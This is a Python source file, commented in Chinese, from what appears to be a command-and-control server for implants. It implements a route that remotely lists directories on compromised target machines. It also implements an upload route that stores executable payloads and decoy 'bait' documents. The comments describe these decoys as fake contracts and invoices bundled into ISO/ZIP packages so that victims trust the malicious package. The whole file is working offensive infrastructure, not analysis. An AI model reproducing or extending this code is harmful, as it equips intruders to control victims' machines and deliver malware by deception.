# -*- coding: utf-8 -*-
"""列表/上传路由实现（自 routes_files.py 拆出，1.1.1）：FileUploadMixin._ls/_upload。"""
"""文件与投递路由：loot / payloads / bait / deliver / share / ls / pull / push /
grab / collect / upload，以及三个实现辅助 _ls / _upload / _deliver。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class FileUploadMixin:
    def _ls(self, h, body):
        """把植入体的 `ls` 文本回显解析成结构化条目。

        为什么不新增一个 JSON 命令：
            C# 轨（44KB 静态产物）和 APK 轨都已经实现了 ls，再让它们各
            多吐一份 JSON 就得重新编译、重新投递全部样本。服务端解析这
            4 列固定格式成本极低，兼容性最好。

        格式（三轨一致）：
            d     1048576  2026-01-02 03:04  name
            -          12  2026-01-02 03:04  name
        """
        srv = self.server
        sid = body["session"]
        path = (body.get("path") or "").strip()

        sess = srv.registry.get(sid)
        if not sess:
            return h._send(404, {"error": "会话不存在"})

        # 目标机的「当前目录」只能靠 pwd 问出来，服务端不维护它。
        # Python 轨有 _cmd_pwd，C# / APK 轨也有；万一某轨没实现，
        # 退回 "." 让目标机按自己的 CWD 解释，而不是直接报错。
        from .. import transfer
        cwd = path
        if not cwd:
            try:
                tid = srv.task(sid, "pwd", {})
                st, blob = transfer._wait_task(srv, tid, timeout=60)
                if st == 2:
                    cwd = _txt(blob).strip().splitlines()[-1].strip()
            except Exception:
                cwd = ""

        tid = srv.task(sid, "ls", {"path": cwd or "."})
        from .. import transfer
        try:
            status, blob = transfer._wait_task(srv, tid, timeout=90)
        except transfer.TransferError as exc:
            return h._send(400, {"error": str(exc)})

        text = _txt(blob)
        if status != 2:
            return h._send(400, {"error": text.strip()[:400] or "ls 失败"})

        entries = []
        for line in text.splitlines():
            line = line.rstrip()
            if not line.strip():
                continue
            # 兼容旧 Android 载荷的 ls 输出：
            #   2026-12-28 22:22   17  name
            #   <DIR>            -  name/
            m = re.match(r"^\s*(\d{4}-\d{2}-\d{2}) (\d{2}:\d{2})\s+(\d+)\s+(.+?)\s*$", line)
            if m:
                entries.append({"name": m.group(4).strip(), "dir": False,
                                "size": int(m.group(3)),
                                "mtime": m.group(1) + " " + m.group(2), "raw": line})
                continue
            m = re.match(r"^\s*<DIR>\s+-\s+(.+?)/?\s*$", line)
            if m:
                entries.append({"name": m.group(1).strip(), "dir": True,
                                "size": 0, "mtime": "", "raw": line})
                continue
            # 日期列自带一个空格（"2026-01-02 03:04"），所以必须切 5 段
            # 而不是 4 段，否则时间会粘到文件名上。
            parts = line.split(None, 4)
            if len(parts) < 5:
                continue
            kind, size, date, clock, name = parts
            if kind not in ("d", "-", "l"):
                continue
            is_dir = kind in ("d", "l")
            try:
                size_i = int(size)
            except ValueError:
                size_i = 0
            entries.append({
                "name": name.strip(),
                "dir": is_dir,
                "size": 0 if is_dir else size_i,
                "mtime": (date + " " + clock).strip(),
                "raw": line,
            })

        # 目录优先、再按名字排序，和资源管理器观感一致
        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        return h._send(200, {"path": cwd or ".", "entries": entries,
                             "task_id": tid, "raw": text})

    # -------------------------------------------------------- 投递文件生成 --
    # ------------------------------------------------------------ 上传 --
    def _upload(self, h, body):
        """接收操作员本机文件，落盘到服务器，供投递模块当载荷/诱饵用。

        为什么用 base64 JSON 而不是 multipart/form-data
            Handler._body() 的契约是「Content-Length + json.loads」，全站
            十几个端点都依赖它。为了一个上传接口把 _body() 改成 multipart
            解析器，风险面远大于收益（边界解析、分块、文件名编码全是坑）。
            base64 只是把线上体积放大 33%，而实际载荷在 100 KB ~ 9 MB 量级，
            浏览器 fetch 一次传完毫无压力。

        两种用途（role）
            payload  可执行载荷（exe/pyz/apk…），投递时被包进外壳
            bait     诱饵真文件（pdf/docx/xlsx/图片…），原样放进 iso/zip 的
                     诱饵目录，目标解压后看到一份真实合同/发票。
                     会自然认为整个包都是正常资料
        """
        name = os.path.basename((body.get("name") or "").strip())
        data_b64 = body.get("data") or ""
        role = (body.get("role") or "payload").lower()
        if not name or not data_b64:
            return h._send(400, {"error": "缺少 name / data"})

        try:
            blob = base64.b64decode(data_b64, validate=False)
        except Exception as exc:
            return h._send(400, {"error": "base64 解码失败: %s" % exc})
        if not blob:
            return h._send(400, {"error": "文件为空"})
        if len(blob) > 96 * 1024 * 1024:
            return h._send(413, {"error": "文件过大（上限 96 MB）"})

        root = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(root, exist_ok=True)

        if role == "bait":
            dst_dir = os.path.join(root, "_bait")
        else:
            dst_dir = root
        os.makedirs(dst_dir, exist_ok=True)

        # 落盘名：保留原文件名（操作员要能认出来），前面加短前缀避免
        # 覆盖服务器上已有的构建产物，也避免同名上传互相踩。
        safe = re.sub(r"[^\w.\-()\u4e00-\u9fff ]+", "_", name)[:120]
        stored = ("up_%s_%s" % (_tag8(), safe)) if role != "bait" else safe
        dst = os.path.join(dst_dir, stored)
        with open(dst, "wb") as fh:
            fh.write(blob)

        rel = os.path.relpath(dst, root).replace("\\", "/")
        return h._send(200, {"ok": True, "name": stored, "rel": rel,
                             "role": role, "size": len(blob),
                             "path": dst})

    # ------------------------------------------------------------ 投递 --
